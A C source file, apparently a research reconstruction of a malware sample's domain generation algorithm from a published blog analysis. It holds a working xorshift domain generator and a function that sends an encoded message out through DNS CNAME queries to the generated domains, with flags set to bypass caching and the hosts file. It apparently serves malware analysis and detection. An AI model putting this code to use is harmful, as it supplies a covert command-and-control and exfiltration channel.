/* Behavioral reconstruction from https://bin.re/blog/advent-of-dgas-day-4/.
 * Not original malware source or bytes. No entry point; not executed.
 * Reproduces sample A's documented generator and CNAME query options.
 * Caller supplies the per-message encoded label and internal resolver.
 * ARP key recovery, payload execution and the decoy stager are omitted.
 */
#include <windows.h>
#include <windns.h>
#include <stdint.h>
#include <stdio.h>
#include <time.h>

static uint32_t step(uint32_t x) {
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    return x;
}

static void make_label(uint32_t seed, char *out) {
    static const char alphabet[] = "abcdefghijklmnopqrstuvwxyz";
    uint32_t state = seed;
    unsigned length = 6 + step(state) % 7;
    for (unsigned i = 0; i < length; ++i) {
        state = step(state);
        out[i] = alphabet[state % 26];
    }
    out[length] = 0;
}

void candidate_queries(struct tm *calendar, const char *message,
                       PIP4_ARRAY resolver) {
    static const char *suffixes[] = {
        "lol", "lat", "top", "link", "cyou", "in", "sbs", "work", "casa", "com"
    };
    if (calendar->tm_wday != 6) return;
    uint32_t seed = ((calendar->tm_year + 1900) << 16) | (calendar->tm_yday / 7);
    char label[13], domain[256], query[512];
    make_label(seed, label);
    for (unsigned i = 0; i < sizeof(suffixes) / sizeof(suffixes[0]); ++i) {
        snprintf(domain, sizeof(domain), "%s.%s", label, suffixes[i]);
        snprintf(query, sizeof(query), "%s.z58j5w3k00.%s", message, domain);
        PDNS_RECORD records = NULL;
        DnsQuery_A(query, DNS_TYPE_CNAME,
                   DNS_QUERY_BYPASS_CACHE | DNS_QUERY_NO_HOSTS_FILE |
                   DNS_QUERY_NO_NETBT | DNS_QUERY_NO_MULTICAST,
                   resolver, &records, NULL);
        if (records) DnsRecordListFree(records, DnsFreeRecordList);
    }
}
